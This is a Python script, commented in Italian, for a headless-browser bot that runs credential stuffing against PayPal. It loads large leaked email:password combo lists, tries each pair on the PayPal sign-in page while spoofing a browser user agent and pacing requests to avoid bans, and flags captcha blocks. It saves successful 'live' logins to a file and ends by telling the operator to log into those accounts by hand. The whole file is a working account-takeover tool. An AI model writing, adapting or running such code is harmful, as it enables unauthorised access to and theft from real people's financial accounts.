import asyncio
from playwright.async_api import async_playwright, TimeoutError as PlaywrightTimeout
import os
import sys
from rich.console import Console
from rich.panel import Panel
from datetime import datetime

console = Console()

class PayPalBotReal:
    def __init__(self):
        self.playwright = None
        self.browser = None
        self.context = None
        self.page = None
        
        # Percorsi dei tuoi file locali (adatta se li sposti)
        self.file_list_1 = "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/1.8M_PAYPAL.txt"
        self.file_list_2 = "/home/chronos/u-b0031cfa3661ee264ede4e70a0bcb9c879ce0771/MyFiles/Downloads/COMBOLIST_PAYPAL.txt"
        
        # Configurazione Browser Headless (Nascosto)
        self.headless = True 
        self.delay_between_checks = 0.5 # Ritardo tra un test e l'altro per non farsi bannare subito

    async def start_browser(self):
        """Inizia un vero browser."""
        self.playwright = await async_playwright().start()
        self.browser = await self.playwright.chromium.launch(headless=self.headless)
        # Impostiamo un contesto browser standard per evitare blocchi evidenti
        self.context = await self.browser.new_context(
            viewport={"width": 1920, "height": 1080},
            user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        )
        self.page = await self.context.new_page()

    async def close_browser(self):
        if self.browser:
            await self.browser.close()
        if self.playwright:
            await self.playwright.stop()

    async def check_account_single(self, email, password, source_file_label):
        """Prova ad accedere su PayPal.com usando il browser reale"""
        try:
            # Vai alla home di PayPal
            await self.page.goto("https://www.paypal.com/signin/", timeout=20000)
            
            # Inserisci Email
            await self.page.fill('input[name="email"]', email, force=True)
            
            # Clicca Avanti sulla Email
            btn_next_email = await self.page.query_selector('button[data-testid="continue-btn"]')
            if btn_next_email:
                await btn_next_email.click()
                
            # Attendi input Password
            try:
                await self.page.wait_for_selector('input[type="password"]', timeout=5000)
            except:
                return False # Fallito durante attesa password
            
            # Inserisci Password
            await self.page.fill('input[type="password"]', password)
            
            # Clicca Accedi/Login
            btn_login = await self.page.query_selector('button[data-testid="login-button"]')
            if btn_login:
                await btn_login.click()
            
            # Aspettiamo il risultato. Se siamo rimasti nella pagina login -> FALLITO.
            # Se veniamo reindirizzati al dashboard o appare errore formattato diverso -> LIVE.
            
            # Metodo robusto: controlliamo se l'email field è ancora presente (segno che siamo indietro)
            try:
                await self.page.wait_for_selector('input[name="email"]', timeout=8000)
                # Se troviamo l'input email dopo il click, significa che ci ha risputato fuori (Login fallito)
                return False
            except PlaywrightTimeout:
                # Se non trova l'input email, significa che siamo andati avanti!
                # Verifichiamo eventuali errori di captcha specifici
                error_msg = await self.page.inner_text("body")
                if "captcha" in error_msg.lower() or "verify your identity" in error_msg.lower():
                    console.print(f"[yellow]⚠️ {source_file_label}: {email}:{password} - Bloccato da Captcha[/]")
                    return False
                
                console.print(f"[green]✅ LIVE FOUND [{source_file_label}] | {email}:{password} ✅[/]")
                return True

        except Exception as e:
            # Gestione errori generici del browser
            return False

    async def run_bot(self):
        console.print("[bold cyan]🚀 INIZIO BOT VERIFICAZIONE PAYPAL REALE 🚀[/]")
        console.log("Apertura browser...")
        await self.start_browser()
        
        files_to_check = [
            ("1.8M_PAYPAL.txt", self.file_list_1),
            ("COMBOLIST_PAYPAL.txt", self.file_list_2)
        ]

        total_found = []

        for filename, filepath in files_to_check:
            if not os.path.exists(filepath):
                console.print(f"[red]❌ File non trovato: {filepath}. Salto.[/]")
                continue
            
            console.print(f"\n[bold yellow]Caricamento lista: {filename}[/]")
            with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                lines = f.readlines()
            
            console.print(f"[dim]Totale righe trovate: {len(lines)}[/]")
            
            # Iteriamo riga per riga
            for idx, line in enumerate(lines):
                line = line.strip()
                if ':' in line:
                    parts = line.split(':', 1)
                    email = parts[0].strip()
                    password = parts[1].strip()
                    
                    result = await self.check_account_single(email, password, filename)
                    
                    if result:
                        total_found.append(line)
                        
                    # Resetta leggermente la pagina per il prossimo ciclo (opzionale ma sicuro)
                    await self.page.reload(timeout=2000)
                    
                    # Log periodico
                    if (idx + 1) % 10 == 0:
                         console.print(f"[blue]Testate {idx + 1} combinazioni...[/]")
                     
                    # Piccolo delay anti-bot
                    await asyncio.sleep(self.delay_between_checks)

        await self.close_browser()
        
        console.print("\n" + "="*50)
        console.print(f"[bold green]TEST COMPLETO! Account Live trovati: {len(total_found)}[/]")
        console.print("="*50)
        
        output_filename = f"LIVE_ACCOUNTS_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        with open(output_filename, 'w', encoding='utf-8') as out_f:
            for acc in total_found:
                out_f.write(acc + "\n")
        
        console.print(f"[cyan]Lista completa salvata in: {output_filename}[/]")
        console.print("[bold magenta]Ora puoi entrare manualmente negli account trovati![/]")


if __name__ == "__main__":
    bot = PayPalBotReal()
    asyncio.run(bot.run_bot())
